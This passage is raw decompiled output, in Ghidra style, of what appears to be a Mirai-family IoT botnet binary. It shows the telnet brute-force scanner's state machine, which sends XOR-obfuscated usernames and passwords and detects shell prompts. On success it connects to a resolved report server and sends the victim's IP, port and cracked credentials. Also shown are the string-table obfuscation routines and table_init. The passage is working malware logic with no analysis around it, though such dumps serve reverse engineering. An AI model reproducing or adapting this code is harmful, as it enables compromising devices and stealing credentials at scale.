                        cVar17 = *(char *)((int)piVar22 + iVar5 + 0x1b);
                        if (((cVar17 != '>' && cVar17 != ':') && (cVar17 != '$')) &&
                           ((cVar17 != '#' && (cVar17 != '%')))) {
                          iVar5 = (int)piVar22 + iVar5 + 0x1c;
                          do {
                            iVar19 = iVar19 + -1;
                            if (iVar19 == 0) goto LAB_000163ec;
                            cVar17 = *(char *)(iVar5 + -2);
                          } while ((((cVar17 != '>' && cVar17 != ':') && (cVar17 != '$')) &&
                                   (cVar17 != '#')) && (iVar5 = iVar5 + -1, cVar17 != '%'));
                        }
                        iVar19 = iVar19 + 1;
                        table_lock_val(0x26);
                        table_lock_val(0x27);
                      }
                      send(piVar22[1],*(void **)*piVar22,(uint)*(byte *)((undefined4 *)*piVar22 + 3)
                           ,0x4000);
                      send(piVar22[1],DAT_00016010,2,0x4000);
                      piVar22[3] = 4;
                      goto LAB_00016550;
                    case 4:
                      iVar5 = piVar22[6];
                      iVar19 = iVar5 + -1;
                      if (iVar19 < 1) {
LAB_000164d4:
                        table_unlock_val(0x25);
                        uVar14 = table_retrieve_val(0x25,&local_3c);
                        iVar19 = util_memsearch(piVar24,piVar22[6],uVar14,local_3c - 1);
                        iVar19 = iVar19 + 1;
                        if (iVar19 != 0) {
                          iVar19 = 1;
                        }
                        if (iVar19 == 0) {
                          table_lock_val(0x25);
                          iVar5 = piVar22[3];
                          goto switchD_00015bec_default;
                        }
                        table_lock_val(0x25);
                      }
                      else {
                        cVar17 = *(char *)((int)piVar22 + iVar5 + 0x1b);
                        if (((cVar17 != '>' && cVar17 != ':') && (cVar17 != '$')) && (cVar17 != '#')
                           ) {
                          iVar5 = (int)piVar22 + iVar5 + 0x1c;
                          do {
                            iVar19 = iVar19 + -1;
                            if (iVar19 == 0) goto LAB_000164d4;
                            cVar17 = *(char *)(iVar5 + -2);
                          } while (((cVar17 != '>' && cVar17 != ':') && (cVar17 != '$')) &&
                                  (iVar5 = iVar5 + -1, cVar17 != '#'));
                        }
                        iVar19 = iVar19 + 1;
                        table_lock_val(0x25);
                      }
                      send(piVar22[1],*(void **)(*piVar22 + 4),(uint)*(byte *)(*piVar22 + 0xd),
                           0x4000);
                      send(piVar22[1],DAT_00016010,2,0x4000);
                      piVar22[3] = 5;
LAB_00016550:
                      if (iVar19 == 0) goto LAB_00015b5c;
                      break;
                    case 5:
                      iVar26 = piVar22[6];
                      iVar19 = iVar26 + -1;
                      if (iVar19 < 1) goto switchD_00015bec_default;
                      cVar17 = *(char *)((int)piVar22 + iVar26 + 0x1b);
                      if (((cVar17 != '>' && cVar17 != ':') && (cVar17 != '$')) &&
                         ((cVar17 != '#' && (cVar17 != '%')))) {
                        iVar26 = (int)piVar22 + iVar26 + 0x1c;
                        do {
                          iVar19 = iVar19 + -1;
                          if (iVar19 == 0) goto switchD_00015bec_default;
                          cVar17 = *(char *)(iVar26 + -2);
                        } while (((cVar17 != '>' && cVar17 != ':') && (cVar17 != '$')) &&
                                ((cVar17 != '#' && (iVar26 = iVar26 + -1, cVar17 != '%'))));
                      }
                      iVar19 = iVar19 + 1;
                      table_unlock_val(0x1e);
                      pvVar7 = (void *)table_retrieve_val(0x1e,&local_3c);
                      send(piVar22[1],pvVar7,local_3c,0x4000);
                      send(piVar22[1],DAT_00016010,2,0x4000);
                      table_lock_val(0x1e);
                      piVar22[3] = 6;
                      break;
                    case 6:
                      iVar26 = piVar22[6];
                      iVar19 = iVar26 + -1;
                      if (iVar19 < 1) goto switchD_00015bec_default;
                      cVar17 = *(char *)((int)piVar22 + iVar26 + 0x1b);
                      if (((cVar17 != '>' && cVar17 != ':') && (cVar17 != '$')) &&
                         ((cVar17 != '#' && (cVar17 != '%')))) {
                        iVar26 = (int)piVar22 + iVar26 + 0x1c;
                        do {
                          iVar19 = iVar19 + -1;
                          if (iVar19 == 0) goto switchD_00015bec_default;
                          cVar17 = *(char *)(iVar26 + -2);
                        } while ((((cVar17 != '>' && cVar17 != ':') && (cVar17 != '$')) &&
                                 (cVar17 != '#')) && (iVar26 = iVar26 + -1, cVar17 != '%'));
                      }
                      iVar19 = iVar19 + 1;
                      table_unlock_val(0x21);
                      pvVar7 = (void *)table_retrieve_val(0x21,&local_3c);
                      send(piVar22[1],pvVar7,local_3c,0x4000);
                      send(piVar22[1],DAT_00016010,2,0x4000);
                      table_lock_val(0x21);
                      piVar22[3] = 7;
                      break;
                    case 7:
                      iVar26 = piVar22[6];
                      iVar19 = iVar26 + -1;
                      if (iVar19 < 1) goto switchD_00015bec_default;
                      cVar17 = *(char *)((int)piVar22 + iVar26 + 0x1b);
                      if ((((cVar17 != '>' && cVar17 != ':') && (cVar17 != '$')) && (cVar17 != '#'))
                         && (cVar17 != '%')) {
                        iVar26 = (int)piVar22 + iVar26 + 0x1c;
                        do {
                          iVar19 = iVar19 + -1;
                          if (iVar19 == 0) goto switchD_00015bec_default;
                          cVar17 = *(char *)(iVar26 + -2);
                        } while (((cVar17 != '>' && cVar17 != ':') && (cVar17 != '$')) &&
                                ((cVar17 != '#' && (iVar26 = iVar26 + -1, cVar17 != '%'))));
                      }
                      iVar19 = iVar19 + 1;
                      table_unlock_val(0x1f);
                      pvVar7 = (void *)table_retrieve_val(0x1f,&local_3c);
                      send(piVar22[1],pvVar7,local_3c,0x4000);
                      send(piVar22[1],DAT_00016010,2,0x4000);
                      table_lock_val(0x1f);
                      piVar22[3] = 8;
                      break;
                    case 8:
                      iVar26 = piVar22[6];
                      iVar19 = iVar26 + -1;
                      if (iVar19 < 1) goto switchD_00015bec_default;
                      cVar17 = *(char *)((int)piVar22 + iVar26 + 0x1b);
                      if (((cVar17 != '>' && cVar17 != ':') && (cVar17 != '$')) &&
                         ((cVar17 != '#' && (cVar17 != '%')))) {
                        iVar26 = (int)piVar22 + iVar26 + 0x1c;
                        do {
                          iVar19 = iVar19 + -1;
                          if (iVar19 == 0) goto switchD_00015bec_default;
                          cVar17 = *(char *)(iVar26 + -2);
                        } while (((cVar17 != '>' && cVar17 != ':') && (cVar17 != '$')) &&
                                ((cVar17 != '#' && (iVar26 = iVar26 + -1, cVar17 != '%'))));
                      }
                      iVar19 = iVar19 + 1;
                      table_unlock_val(0x1d);
                      pvVar7 = (void *)table_retrieve_val(0x1d,&local_3c);
                      send(piVar22[1],pvVar7,local_3c,0x4000);
                      send(piVar22[1],DAT_00016010,2,0x4000);
                      table_lock_val(0x1d);
                      piVar22[3] = 9;
                      break;
                    case 9:
                      iVar26 = piVar22[6];
                      iVar19 = iVar26 + -1;
                      if (iVar19 < 1) goto switchD_00015bec_default;
                      cVar17 = *(char *)((int)piVar22 + iVar26 + 0x1b);
                      if (((cVar17 != '>' && cVar17 != ':') && (cVar17 != '$')) &&
                         ((cVar17 != '#' && (cVar17 != '%')))) {
                        iVar26 = (int)piVar22 + iVar26 + 0x1c;
                        do {
                          iVar19 = iVar19 + -1;
                          if (iVar19 == 0) goto switchD_00015bec_default;
                          cVar17 = *(char *)(iVar26 + -2);
                        } while ((((cVar17 != '>' && cVar17 != ':') && (cVar17 != '$')) &&
                                 (cVar17 != '#')) && (iVar26 = iVar26 + -1, cVar17 != '%'));
                      }
                      iVar19 = iVar19 + 1;
                      table_unlock_val(0x20);
                      pvVar7 = (void *)table_retrieve_val(0x20,&local_3c);
                      send(piVar22[1],pvVar7,local_3c,0x4000);
                      send(piVar22[1],DAT_00016010,2,0x4000);
                      table_lock_val(0x20);
                      piVar22[3] = 10;
                      break;
                    case 10:
                      iVar26 = piVar22[6];
                      iVar19 = iVar26 + -1;
                      if (iVar19 < 1) goto switchD_00015bec_default;
                      cVar17 = *(char *)((int)piVar22 + iVar26 + 0x1b);
                      if ((((cVar17 != '>' && cVar17 != ':') && (cVar17 != '$')) && (cVar17 != '#'))
                         && (cVar17 != '%')) {
                        iVar26 = (int)piVar22 + iVar26 + 0x1c;
                        do {
                          iVar19 = iVar19 + -1;
                          if (iVar19 == 0) goto switchD_00015bec_default;
                          cVar17 = *(char *)(iVar26 + -2);
                        } while (((cVar17 != '>' && cVar17 != ':') && (cVar17 != '$')) &&
                                ((cVar17 != '#' && (iVar26 = iVar26 + -1, cVar17 != '%'))));
                      }
                      iVar19 = iVar19 + 1;
                      table_unlock_val(0x22);
                      pvVar7 = (void *)table_retrieve_val(0x22,&local_3c);
                      send(piVar22[1],pvVar7,local_3c,0x4000);
                      send(piVar22[1],DAT_00016010,2,0x4000);
                      table_lock_val(0x22);
                      piVar22[3] = 0xb;
                      break;
                    case 0xb:
                      table_unlock_val(0x24);
                      uVar14 = table_retrieve_val(0x24,&local_3c);
                      iVar5 = util_memsearch(piVar24,piVar22[6],uVar14,local_3c - 1);
                      if (iVar5 == -1) {
                        table_lock_val(0x24);
                        table_unlock_val(0x23);
                        uVar14 = table_retrieve_val(0x23,&local_3c);
                        iVar19 = util_memsearch(piVar24,piVar22[6],uVar14,local_3c - 1);
                        table_lock_val(0x23);
                        if (iVar19 != -1) {
                          if (0 < iVar19) {
                            local_2a[0] = (undefined2)piVar22[5];
                            local_3c = piVar22[4];
                            puVar23 = (undefined4 *)*piVar22;
                            _Var4 = fork();
                            if (_Var4 < 1 && _Var4 != -1) {
                              iVar5 = socket(2,1,0);
                              if (iVar5 == -1) {
LAB_00016a70:
                                exit(0);
                              }
                              table_unlock_val(0x29);
                              table_retrieve_val(0x29,0);
                              puVar13 = (undefined1 *)resolv_lookup();
                              if (puVar13 != (undefined1 *)0x0) {
                                local_60.sa_family = 2;
                                iVar19 = *(int *)(puVar13 + 4);
                                uVar14 = rand_next();
                                __aeabi_uidivmod(uVar14,*puVar13);
                                local_60.sa_data._2_4_ =
                                     *(undefined4 *)(iVar19 + extraout_r1_00 * 4);
                                local_60.sa_data._0_2_ = 0xd15f;
                                resolv_entries_free(puVar13);
                                table_lock_val(0x29);
                                iVar19 = connect(iVar5,&local_60,0x10);
                                if (iVar19 == -1) {
                                  close(iVar5);
                                  exit(0);
                                }
                                local_38 = local_38 & 0xffffff00;
                                send(iVar5,&local_38,1,0x4000);
                                send(iVar5,&local_3c,4,0x4000);
                                send(iVar5,local_2a,2,0x4000);
                                send(iVar5,puVar23 + 3,1,0x4000);
                                send(iVar5,(void *)*puVar23,(uint)*(byte *)(puVar23 + 3),0x4000);
                                send(iVar5,(void *)((int)puVar23 + 0xd),1,0x4000);
                                send(iVar5,(void *)puVar23[1],(uint)*(byte *)((int)puVar23 + 0xd),
                                     0x4000);
                                close(iVar5);
                                goto LAB_00016a70;
                              }
                            }
                            close(piVar22[1]);
                            piVar22[1] = -1;
                            piVar22[3] = 0;
                          }
                          goto LAB_00016550;
                        }
                        goto LAB_00015b5c;
                      }
                      table_lock_val(0x24);
                      close(piVar22[1]);
                      cVar17 = (char)piVar22[0x47] + '\x01';
                      piVar22[1] = -1;
                      *(char *)(piVar22 + 0x47) = cVar17;
                      if (cVar17 == '\x1e') {
                        piVar22[3] = 0;
                        *(undefined1 *)(piVar22 + 0x47) = 0;
                      }
                      else {
                        setup_connection(piVar22);
                      }
                      iVar19 = -1;
                      break;
                    default:
                      goto switchD_00015bec_default;
                    }
                    iVar5 = piVar22[6];
                    if (iVar5 <= iVar19) {
                      iVar19 = iVar5;
                    }
                    piVar22[6] = iVar5 - iVar19;
                    memmove(piVar24,(char *)((int)piVar24 + iVar19));
                  } while( true );
                }
                if (sVar11 == 0) {
                  *piVar10 = 0x68;
                }
                else {
                  if (sVar11 != -1) goto LAB_00015bc8;
                  if (*piVar10 == 0xb) goto LAB_00015c74;
                }
                uVar15 = close(piVar22[1]);
                bVar18 = (char)piVar22[0x47] + 1;
                uVar25 = (uint)bVar18;
                *(byte *)(piVar22 + 0x47) = bVar18;
                uVar9 = uVar25;
                if (0x1d < uVar25) {
                  uVar15 = 0;
                  uVar9 = uVar15;
                }
                piVar22[1] = -1;
                if (uVar25 < 0x1e) {
                  setup_connection(piVar22);
                }
                else {
                  piVar22[3] = uVar15;
                  *(char *)(piVar22 + 0x47) = (char)uVar9;
                }
              }
            }
          }
LAB_00015c74:
          local_34 = local_34 + 1;
        } while (local_34 < 0x80);
      } while( true );
    }
    close(*DAT_00015ee4);
  }
  exit(0);
}

// ---- table_retrieve_val @ 00016ac8 ----

undefined4 table_retrieve_val(int param_1,uint *param_2)

{
  undefined4 uVar1;
  uint uVar2;
  
  uVar2 = param_1 * 8 + DAT_00016ae8;
  if (param_2 != (uint *)0x0) {
    uVar2 = (uint)*(ushort *)(uVar2 + 4);
  }
  uVar1 = *(undefined4 *)(param_1 * 8 + DAT_00016ae8);
  if (param_2 != (uint *)0x0) {
    *param_2 = uVar2;
  }
  return uVar1;
}

// ---- table_lock_val @ 00016aec ----

void table_lock_val(int param_1)

{
  int *piVar1;
  undefined4 uVar2;
  int iVar3;
  
  piVar1 = (int *)(param_1 * 8 + DAT_00016b84);
  uVar2 = *DAT_00016b88;
  if ((short)piVar1[1] != 0) {
    iVar3 = 0;
    do {
      *(byte *)(iVar3 + *piVar1) = (byte)uVar2 ^ *(byte *)(iVar3 + *piVar1);
      *(byte *)(iVar3 + *piVar1) = (byte)((uint)uVar2 >> 8) ^ *(byte *)(iVar3 + *piVar1);
      *(byte *)(iVar3 + *piVar1) = (byte)((uint)uVar2 >> 0x10) ^ *(byte *)(iVar3 + *piVar1);
      *(byte *)(iVar3 + *piVar1) = (byte)((uint)uVar2 >> 0x18) ^ *(byte *)(iVar3 + *piVar1);
      iVar3 = iVar3 + 1;
    } while (iVar3 < (int)(uint)*(ushort *)(piVar1 + 1));
  }
  return;
}

// ---- table_unlock_val @ 00016b8c ----

void table_unlock_val(int param_1)

{
  int *piVar1;
  undefined4 uVar2;
  int iVar3;
  
  piVar1 = (int *)(param_1 * 8 + DAT_00016c24);
  uVar2 = *DAT_00016c28;
  if ((short)piVar1[1] != 0) {
    iVar3 = 0;
    do {
      *(byte *)(iVar3 + *piVar1) = (byte)uVar2 ^ *(byte *)(iVar3 + *piVar1);
      *(byte *)(iVar3 + *piVar1) = (byte)((uint)uVar2 >> 8) ^ *(byte *)(iVar3 + *piVar1);
      *(byte *)(iVar3 + *piVar1) = (byte)((uint)uVar2 >> 0x10) ^ *(byte *)(iVar3 + *piVar1);
      *(byte *)(iVar3 + *piVar1) = (byte)((uint)uVar2 >> 0x18) ^ *(byte *)(iVar3 + *piVar1);
      iVar3 = iVar3 + 1;
    } while (iVar3 < (int)(uint)*(ushort *)(piVar1 + 1));
  }
  return;
}

// ---- table_init @ 00016c2c ----

void table_init(void)

{
  int iVar1;
  undefined4 uVar2;
  void *pvVar3;
  
  pvVar3 = malloc(0x24);
  iVar1 = DAT_00017744;
  util_memcpy(pvVar3,DAT_00017748,0x24);
  *(void **)(iVar1 + 8) = pvVar3;
  *(undefined2 *)(iVar1 + 0xc) = 0x24;
  pvVar3 = malloc(0xf);
  uVar2 = DAT_0001774c;
  util_memcpy(pvVar3,DAT_0001774c,0xf);
  *(undefined2 *)(iVar1 + 0x144) = 0xf;
  *(void **)(iVar1 + 0x140) = pvVar3;
  pvVar3 = malloc(0xf);
  util_memcpy(pvVar3,uVar2,0xf);
  *(undefined2 *)(iVar1 + 0x14c) = 0xf;
  *(void **)(iVar1 + 0x148) = pvVar3;
  pvVar3 = malloc(7);
  util_memcpy(pvVar3,DAT_00017750,7);
  *(void **)(iVar1 + 0x10) = pvVar3;
  *(undefined2 *)(iVar1 + 0x14) = 7;
  pvVar3 = malloc(5);
  util_memcpy(pvVar3,DAT_00017754,5);
  *(void **)(iVar1 + 0x18) = pvVar3;
  *(undefined2 *)(iVar1 + 0x1c) = 5;
  pvVar3 = malloc(4);
  util_memcpy(pvVar3,DAT_00017758,4);
  *(void **)(iVar1 + 0x20) = pvVar3;
  *(undefined2 *)(iVar1 + 0x24) = 4;
  pvVar3 = malloc(6);
  util_memcpy(pvVar3,DAT_0001775c,6);
  *(undefined2 *)(iVar1 + 0x154) = 6;
  *(void **)(iVar1 + 0x150) = pvVar3;
  pvVar3 = malloc(8);
  util_memcpy(pvVar3,DAT_00017760,8);
  *(undefined2 *)(iVar1 + 0x34) = 8;
  *(void **)(iVar1 + 0x30) = pvVar3;
  pvVar3 = malloc(0xe);
  util_memcpy(pvVar3,DAT_00017764,0xe);
  *(void **)(iVar1 + 0x28) = pvVar3;
  *(undefined2 *)(iVar1 + 0x2c) = 0xe;
  pvVar3 = malloc(9);
  util_memcpy(pvVar3,DAT_00017768,9);
  *(void **)(iVar1 + 0x38) = pvVar3;
  *(undefined2 *)(iVar1 + 0x3c) = 9;
  pvVar3 = malloc(6);
  util_memcpy(pvVar3,DAT_0001776c,6);
  *(void **)(iVar1 + 0x40) = pvVar3;
  *(undefined2 *)(iVar1 + 0x44) = 6;
  pvVar3 = malloc(0x10);
  util_memcpy(pvVar3,DAT_00017770,0x10);
  *(undefined2 *)(iVar1 + 0x4c) = 0x10;
  *(void **)(iVar1 + 0x48) = pvVar3;
  pvVar3 = malloc(7);
  util_memcpy(pvVar3,DAT_00017774,7);
  *(void **)(iVar1 + 0x50) = pvVar3;
  *(undefined2 *)(iVar1 + 0x54) = 7;
  pvVar3 = malloc(2);
  util_memcpy(pvVar3,DAT_00017778,2);
  *(void **)(iVar1 + 0x58) = pvVar3;
  *(undefined2 *)(iVar1 + 0x5c) = 2;
  pvVar3 = malloc(4);
  util_memcpy(pvVar3,DAT_0001777c,4);
  *(void **)(iVar1 + 0x60) = pvVar3;
  *(undefined2 *)(iVar1 + 100) = 4;
  pvVar3 = malloc(4);
  util_memcpy(pvVar3,DAT_00017780,4);
  *(void **)(iVar1 + 0x68) = pvVar3;
  *(undefined2 *)(iVar1 + 0x6c) = 4;
  pvVar3 = malloc(4);
  util_memcpy(pvVar3,DAT_00017784,4);
  *(void **)(iVar1 + 0x70) = pvVar3;
  *(undefined2 *)(iVar1 + 0x74) = 4;
  pvVar3 = malloc(5);
  util_memcpy(pvVar3,DAT_00017788,5);
  *(void **)(iVar1 + 0x78) = pvVar3;
  *(undefined2 *)(iVar1 + 0x7c) = 5;
  pvVar3 = malloc(5);
  util_memcpy(pvVar3,DAT_0001778c,5);
  *(void **)(iVar1 + 0x80) = pvVar3;
  *(undefined2 *)(iVar1 + 0x84) = 5;
  pvVar3 = malloc(4);
  util_memcpy(pvVar3,DAT_00017790,4);
  *(void **)(iVar1 + 0x88) = pvVar3;
  *(undefined2 *)(iVar1 + 0x8c) = 4;
  pvVar3 = malloc(4);
  util_memcpy(pvVar3,DAT_00017794,4);
  *(void **)(iVar1 + 0x90) = pvVar3;
  *(undefined2 *)(iVar1 + 0x94) = 4;
  pvVar3 = malloc(6);
  util_memcpy(pvVar3,DAT_00017798,6);
  *(undefined2 *)(iVar1 + 0x15c) = 6;
  *(void **)(iVar1 + 0x158) = pvVar3;
  pvVar3 = malloc(6);
  util_memcpy(pvVar3,DAT_0001779c,6);
  *(undefined2 *)(iVar1 + 0x164) = 6;
  *(void **)(iVar1 + 0x160) = pvVar3;
  pvVar3 = malloc(6);
  util_memcpy(pvVar3,DAT_000177a0,6);
  *(void **)(iVar1 + 0xe8) = pvVar3;
  *(undefined2 *)(iVar1 + 0xec) = 6;
  pvVar3 = malloc(7);
  util_memcpy(pvVar3,DAT_000177a4,7);
  *(void **)(iVar1 + 0xf0) = pvVar3;
  *(undefined2 *)(iVar1 + 0xf4) = 7;
  pvVar3 = malloc(7);
  util_memcpy(pvVar3,DAT_000177a8,7);
  *(void **)(iVar1 + 0xf8) = pvVar3;
  *(undefined2 *)(iVar1 + 0xfc) = 7;
  pvVar3 = malloc(3);
  util_memcpy(pvVar3,DAT_000177ac,3);
  *(undefined2 *)(iVar1 + 0x104) = 3;
  *(void **)(iVar1 + 0x100) = pvVar3;
  pvVar3 = malloc(0xb);
  util_memcpy(pvVar3,DAT_000177b0,0xb);
  *(undefined2 *)(iVar1 + 0x10c) = 0xb;
  *(void **)(iVar1 + 0x108) = pvVar3;
  pvVar3 = malloc(0x16);
  util_memcpy(pvVar3,DAT_000177b4,0x16);
  *(undefined2 *)(iVar1 + 0x114) = 0x16;
  *(void **)(iVar1 + 0x110) = pvVar3;
  pvVar3 = malloc(0x1b);
  util_memcpy(pvVar3,DAT_000177b8,0x1b);
  *(undefined2 *)(iVar1 + 0x11c) = 0x1b;
  *(void **)(iVar1 + 0x118) = pvVar3;
  pvVar3 = malloc(9);
  util_memcpy(pvVar3,DAT_000177bc,9);
  *(undefined2 *)(iVar1 + 0x124) = 9;
  *(void **)(iVar1 + 0x120) = pvVar3;
  pvVar3 = malloc(5);
  util_memcpy(pvVar3,DAT_000177c0,5);
  *(undefined2 *)(iVar1 + 0x134) = 5;
  *(void **)(iVar1 + 0x130) = pvVar3;
  pvVar3 = malloc(8);
  util_memcpy(pvVar3,DAT_000177c4,8);
  *(undefined2 *)(iVar1 + 300) = 8;
  *(void **)(iVar1 + 0x128) = pvVar3;
  pvVar3 = malloc(6);
  util_memcpy(pvVar3,DAT_000177c8,6);
  *(undefined2 *)(iVar1 + 0x13c) = 6;
  *(void **)(iVar1 + 0x138) = pvVar3;
  pvVar3 = malloc(0xe);
  util_memcpy(pvVar3,DAT_000177cc,0xe);
  *(void **)(iVar1 + 0x98) = pvVar3;
  *(undefined2 *)(iVar1 + 0x9c) = 0xe;
  pvVar3 = malloc(0x13);
  util_memcpy(pvVar3,DAT_000177d0,0x13);
  *(void **)(iVar1 + 0xa0) = pvVar3;
  *(undefined2 *)(iVar1 + 0xa4) = 0x13;
  pvVar3 = malloc(0xf);
  util_memcpy(pvVar3,DAT_000177d4,0xf);
  *(void **)(iVar1 + 0xa8) = pvVar3;
  *(undefined2 *)(iVar1 + 0xac) = 0xf;
  pvVar3 = malloc(0xe);
  util_memcpy(pvVar3,DAT_000177d8,0xe);
  *(void **)(iVar1 + 0xb0) = pvVar3;
  *(undefined2 *)(iVar1 + 0xb4) = 0xe;
  pvVar3 = malloc(0x17);
  util_memcpy(pvVar3,DAT_000177dc,0x17);
  *(void **)(iVar1 + 0xb8) = pvVar3;
  *(undefined2 *)(iVar1 + 0xbc) = 0x17;
  pvVar3 = malloc(0x17);
  util_memcpy(pvVar3,DAT_000177e0,0x17);
  *(void **)(iVar1 + 0xc0) = pvVar3;
  *(undefined2 *)(iVar1 + 0xc4) = 0x17;
  pvVar3 = malloc(0xf);
  util_memcpy(pvVar3,DAT_000177e4,0xf);
  *(void **)(iVar1 + 200) = pvVar3;
  *(undefined2 *)(iVar1 + 0xcc) = 0xf;
  pvVar3 = malloc(0x16);
  util_memcpy(pvVar3,DAT_000177e8,0x16);
  *(void **)(iVar1 + 0xd0) = pvVar3;
  *(undefined2 *)(iVar1 + 0xd4) = 0x16;
  pvVar3 = malloc(0xe);
  util_memcpy(pvVar3,DAT_000177ec,0xe);
  *(void **)(iVar1 + 0xd8) = pvVar3;
  *(undefined2 *)(iVar1 + 0xdc) = 0xe;
  pvVar3 = malloc(0xf);
  util_memcpy(pvVar3,DAT_000177f0,0xf);
  *(void **)(iVar1 + 0xe0) = pvVar3;
  *(undefined2 *)(iVar1 + 0xe4) = 0xf;
  pvVar3 = malloc(0x15);
  util_memcpy(pvVar3,DAT_000177f4,0x15);
  *(undefined2 *)(iVar1 + 0x25c) = 0x15;
  *(void **)(iVar1 + 600) = pvVar3;
  pvVar3 = malloc(0x11);
  util_memcpy(pvVar3,DAT_000177f8,0x11);
  *(undefined2 *)(iVar1 + 0x264) = 0x11;
  *(void **)(iVar1 + 0x260) = pvVar3;
  pvVar3 = malloc(0xc);
  util_memcpy(pvVar3,DAT_000177fc,0xc);
  *(undefined2 *)(iVar1 + 0x26c) = 0xc;
  *(void **)(iVar1 + 0x268) = pvVar3;
  pvVar3 = malloc(0x17);
  util_memcpy(pvVar3,DAT_00017800,0x17);
  *(undefined2 *)(iVar1 + 0x16c) = 0x17;
  *(void **)(iVar1 + 0x168) = pvVar3;
  pvVar3 = malloc(0x53);
  util_memcpy(pvVar3,DAT_00017804,0x53);
  *(undefined2 *)(iVar1 + 0x174) = 0x53;
  *(void **)(iVar1 + 0x170) = pvVar3;
  pvVar3 = malloc(0x20);
  util_memcpy(pvVar3,DAT_00017808,0x20);
  *(undefined2 *)(iVar1 + 0x17c) = 0x20;
  *(void **)(iVar1 + 0x178) = pvVar3;
  pvVar3 = malloc(0x30);
  util_memcpy(pvVar3,DAT_0001780c,0x30);
  *(undefined2 *)(iVar1 + 0x184) = 0x30;
  *(void **)(iVar1 + 0x180) = pvVar3;
  pvVar3 = malloc(0xc);
  util_memcpy(pvVar3,DAT_00017810,0xc);
  *(undefined2 *)(iVar1 + 0x18c) = 0xc;
  *(void **)(iVar1 + 0x188) = pvVar3;
  pvVar3 = malloc(9);
  util_memcpy(pvVar3,DAT_00017814,9);
  *(undefined2 *)(iVar1 + 0x194) = 9;
  *(void **)(iVar1 + 400) = pvVar3;
  pvVar3 = malloc(10);
  util_memcpy(pvVar3,DAT_00017818,10);
  *(undefined2 *)(iVar1 + 0x19c) = 10;
  *(void **)(iVar1 + 0x198) = pvVar3;
  pvVar3 = malloc(0xc);
  util_memcpy(pvVar3,DAT_0001781c,0xc);
  *(undefined2 *)(iVar1 + 0x1a4) = 0xc;
  *(void **)(iVar1 + 0x1a0) = pvVar3;
  pvVar3 = malloc(0x10);
  util_memcpy(pvVar3,DAT_00017820,0x10);
  *(undefined2 *)(iVar1 + 0x1ac) = 0x10;
  *(void **)(iVar1 + 0x1a8) = pvVar3;
  pvVar3 = malloc(0x13);
  util_memcpy(pvVar3,DAT_00017824,0x13);
  *(undefined2 *)(iVar1 + 0x1b4) = 0x13;
  *(void **)(iVar1 + 0x1b0) = pvVar3;
  pvVar3 = malloc(8);
  util_memcpy(pvVar3,DAT_00017828,8);
  *(undefined2 *)(iVar1 + 0x1bc) = 8;
  *(void **)(iVar1 + 0x1b8) = pvVar3;
  pvVar3 = malloc(0xb);
  util_memcpy(pvVar3,DAT_0001782c,0xb);
  *(undefined2 *)(iVar1 + 0x1c4) = 0xb;
  *(void **)(iVar1 + 0x1c0) = pvVar3;
  pvVar3 = malloc(0xc);
  util_memcpy(pvVar3,DAT_00017830,0xc);
  *(undefined2 *)(iVar1 + 0x1cc) = 0xc;
  *(void **)(iVar1 + 0x1c8) = pvVar3;
  pvVar3 = malloc(0x12);
  util_memcpy(pvVar3,DAT_00017834,0x12);
  *(undefined2 *)(iVar1 + 0x1d4) = 0x12;
  *(void **)(iVar1 + 0x1d0) = pvVar3;
  pvVar3 = malloc(0x19);
  util_memcpy(pvVar3,DAT_00017838,0x19);
  *(undefined2 *)(iVar1 + 0x1dc) = 0x19;
  *(void **)(iVar1 + 0x1d8) = pvVar3;
  pvVar3 = malloc(0x6f);
  util_memcpy(pvVar3,DAT_0001783c,0x6f);
  *(undefined2 *)(iVar1 + 0x1e4) = 0x6f;
  *(void **)(iVar1 + 0x1e0) = pvVar3;
  pvVar3 = malloc(0x6f);
  util_memcpy(pvVar3,DAT_00017840,0x6f);
  *(undefined2 *)(iVar1 + 0x1ec) = 0x6f;
  *(void **)(iVar1 + 0x1e8) = pvVar3;
  pvVar3 = malloc(0x6e);
  util_memcpy(pvVar3,DAT_00017844,0x6e);
  *(undefined2 *)(iVar1 + 500) = 0x6e;
  *(void **)(iVar1 + 0x1f0) = pvVar3;
  pvVar3 = malloc(0x6e);
  util_memcpy(pvVar3,DAT_00017848,0x6e);
  *(undefined2 *)(iVar1 + 0x1fc) = 0x6e;
  *(void **)(iVar1 + 0x1f8) = pvVar3;
  pvVar3 = malloc(0x75);
  util_memcpy(pvVar3,DAT_0001784c,0x75);
  *(undefined2 *)(iVar1 + 0x204) = 0x75;
  *(void **)(iVar1 + 0x200) = pvVar3;
  pvVar3 = malloc(0x40);
  util_memcpy(pvVar3,DAT_00017850,0x40);
  *(undefined2 *)(iVar1 + 0x20c) = 0x40;
  *(void **)(iVar1 + 0x208) = pvVar3;
  pvVar3 = malloc(0x7b);
  util_memcpy(pvVar3,DAT_00017854,0x7b);
  *(undefined2 *)(iVar1 + 0x214) = 0x7b;
  *(void **)(iVar1 + 0x210) = pvVar3;
  pvVar3 = malloc(0x67);
  util_memcpy(pvVar3,DAT_00017858,0x67);
  *(undefined2 *)(iVar1 + 0x21c) = 0x67;
  *(void **)(iVar1 + 0x218) = pvVar3;
  pvVar3 = malloc(0x7b);
  util_memcpy(pvVar3,DAT_0001785c,0x7b);
  *(undefined2 *)(iVar1 + 0x224) = 0x7b;
  *(void **)(iVar1 + 0x220) = pvVar3;
  pvVar3 = malloc(0x50);
  util_memcpy(pvVar3,DAT_00017860,0x50);
  *(undefined2 *)(iVar1 + 0x22c) = 0x50;
  *(void **)(iVar1 + 0x228) = pvVar3;
  pvVar3 = malloc(0x52);
  util_memcpy(pvVar3,DAT_00017864,0x52);
  *(undefined2 *)(iVar1 + 0x234) = 0x52;
  *(void **)(iVar1 + 0x230) = pvVar3;
  pvVar3 = malloc(0x52);
  util_memcpy(pvVar3,DAT_00017868,0x52);
  *(undefined2 *)(iVar1 + 0x23c) = 0x52;
  *(void **)(iVar1 + 0x238) = pvVar3;
  pvVar3 = malloc(0x52);
  util_memcpy(pvVar3,DAT_0001786c,0x52);
  *(undefined2 *)(iVar1 + 0x244) = 0x52;
  *(void **)(iVar1 + 0x240) = pvVar3;
  pvVar3 = malloc(0x53);
  util_memcpy(pvVar3,DAT_00017870,0x53);
  *(undefined2 *)(iVar1 + 0x24c) = 0x53;
  *(void **)(iVar1 + 0x248) = pvVar3;
  pvVar3 = malloc(0x65);
  util_memcpy(pvVar3,DAT_00017874,0x65);
  *(void **)(iVar1 + 0x250) = pvVar3;
  *(undefined2 *)(iVar1 + 0x254) = 0x65;
  return;
}

// ---- util_strlen @ 00017878 ----

void util_strlen(char *param_1)

{
